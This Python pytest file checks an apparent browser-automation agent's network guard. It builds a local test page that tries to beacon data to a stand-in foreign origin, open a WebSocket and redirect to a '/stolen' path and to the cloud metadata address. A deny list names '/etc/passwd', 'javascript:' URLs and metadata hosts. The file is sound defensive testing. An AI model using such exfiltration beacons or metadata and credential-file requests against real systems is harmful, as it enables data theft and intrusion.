"""The network guard decides in the browser itself what may leave it, whatever a page tries."""
from __future__ import annotations

from typing import Any

import pytest
from controlled_sites import Manifest, Request, Response, RunningSite, Site, page, redirect
from playwright.sync_api import Error, sync_playwright

from qa_agent.browsering.sessions import BrowserSessions
from qa_agent.logic.network_guard import WorkflowNetworkInterceptor
from qa_agent.logic.safety import is_excluded_path

BASE = "http://127.0.0.1:4000/"


@pytest.fixture(scope="module")
def outside():
    with RunningSite(Site("outside", lambda req, state: Response("outside"), Manifest("another origin"))) as site:
        yield site


@pytest.fixture(scope="module")
def inside(outside):
    foreign = outside.url

    def handler(req: Request, state: dict[str, Any]) -> Response:
        if req.path == "/leave":
            return redirect("/leave-now")
        if req.path == "/leave-now":
            return redirect(f"{foreign}stolen")
        if req.path == "/metadata":
            return redirect("http://169.254.169.254/latest/meta-data/")
        if req.path == "/tricks":
            return page("Tricks", f"""<h1>Tricks</h1><a id="popup" href="{foreign}popup" target="_blank">Open</a><form id="f" method="post" action="/orders"><button>Order</button></form>
              <img src="/leave"><img src="{foreign}logo.png"><script src="{foreign}library.js"></script>""", script=f"""
              fetch('{foreign}beacon?data=1').catch(()=>{{}}); navigator.sendBeacon('{foreign}beacon2','x'); fetch('/orders',{{method:'POST'}}).catch(()=>{{}});
              fetch('/logout').catch(()=>{{}}); fetch('/private/list').catch(()=>{{}}); try {{ new WebSocket('{foreign.replace('http', 'ws')}socket') }} catch (e) {{}}""")
        return page("Start", "<h1>Start</h1>")

    with RunningSite(Site("inside", handler, Manifest("tries everything"))) as site:
        yield site


@pytest.fixture(scope="module")
def browser():
    with sync_playwright() as playwright:
        browser = playwright.chromium.launch()
        yield browser
        browser.close()


@pytest.fixture
def session(browser, inside, outside):
    inside.requests.clear()
    outside.requests.clear()
    sessions = BrowserSessions(inside.url, browser=browser, excluded_paths=["/private"])
    yield sessions.main
    sessions.close()


def test_a_foreign_web_socket_is_refused_without_stopping_the_run(session, inside, outside) -> None:
    session.page.goto(inside.url)
    address = outside.url.replace("http", "ws") + "socket"
    outcome = session.page.evaluate("(u) => new Promise(r => { const s = new WebSocket(u); s.onclose = () => r('closed'); setTimeout(() => r('open'), 3000); })", address)
    assert outcome == "closed"
    assert not outside.requests
    assert [b["method"] for b in session.guard.blocked_requests] == ["WEBSOCKET"]


def test_a_page_cannot_send_anything_out_or_change_anything(session, inside, outside) -> None:
    session.page.goto(inside.url + "tricks")
    session.page.click("#popup")
    session.page.wait_for_timeout(500)
    session.page.evaluate("document.getElementById('f').submit()")
    session.page.wait_for_timeout(500)
    reached = {path for _, path in outside.requests}
    assert reached <= {"/logo.png", "/library.js"}  # display resources only
    assert {method for method, _ in inside.requests} == {"GET"}
    assert not {path for _, path in inside.requests} & {"/logout", "/private/list", "/orders"}
    assert all(e.policy_related for e in session.guard.events if e.kind == "policy_block")


@pytest.mark.parametrize("path", ["leave", "metadata"])
def test_every_hop_of_a_redirect_is_checked(session, inside, outside, path: str) -> None:
    with pytest.raises(Error):
        session.page.goto(inside.url + path, timeout=5000)
    assert not outside.requests
    assert session.guard.blocked_requests


def test_an_authorised_sign_in_opens_the_door_briefly() -> None:
    guard = WorkflowNetworkInterceptor(BASE)
    assert not guard.is_permitted(BASE + "login", "POST", "document")[0]
    with guard.authorize_submissions("sign in", limit=2):
        assert guard.is_permitted(BASE + "login", "POST", "document")[0]
        assert not guard.is_permitted("http://127.0.0.1:4001/login", "POST", "document")[0]
        assert not guard.is_permitted(BASE + "session", "DELETE", "fetch")[0]
        assert guard.is_permitted(BASE + "login/step2", "POST", "fetch")[0]
        assert not guard.is_permitted(BASE + "login/step3", "POST", "fetch")[0]
    assert not guard.is_permitted(BASE + "login", "POST", "document")[0]


@pytest.mark.parametrize("allow_mutations", [False, True])
@pytest.mark.parametrize("url", ["javascript:alert(1)", "file:///etc/passwd", "http://169.254.169.254/", "http://metadata.google.internal/", BASE + "users/delete", BASE + "logout"])
def test_some_addresses_are_never_permitted(url: str, allow_mutations: bool) -> None:
    assert not WorkflowNetworkInterceptor(BASE, allow_mutations=allow_mutations).is_permitted(url)[0]


@pytest.mark.parametrize(("url", "rule", "excluded"), [
    ("http://h/admin", "/admin", True), ("http://h/admin/users", "admin", True), ("http://h/administrator", "/admin", False), ("http://h/%61dmin", "/admin", True), ("http://h/ADMIN", "/admin", True),
    ("http://h/files/a.csv", "*.csv", True), ("http://h/#/admin/users", "/admin", True), ("http://h/x", "  ", False),
])
def test_excluded_addresses(url: str, rule: str, excluded: bool) -> None:
    assert is_excluded_path(url, [rule]) is excluded
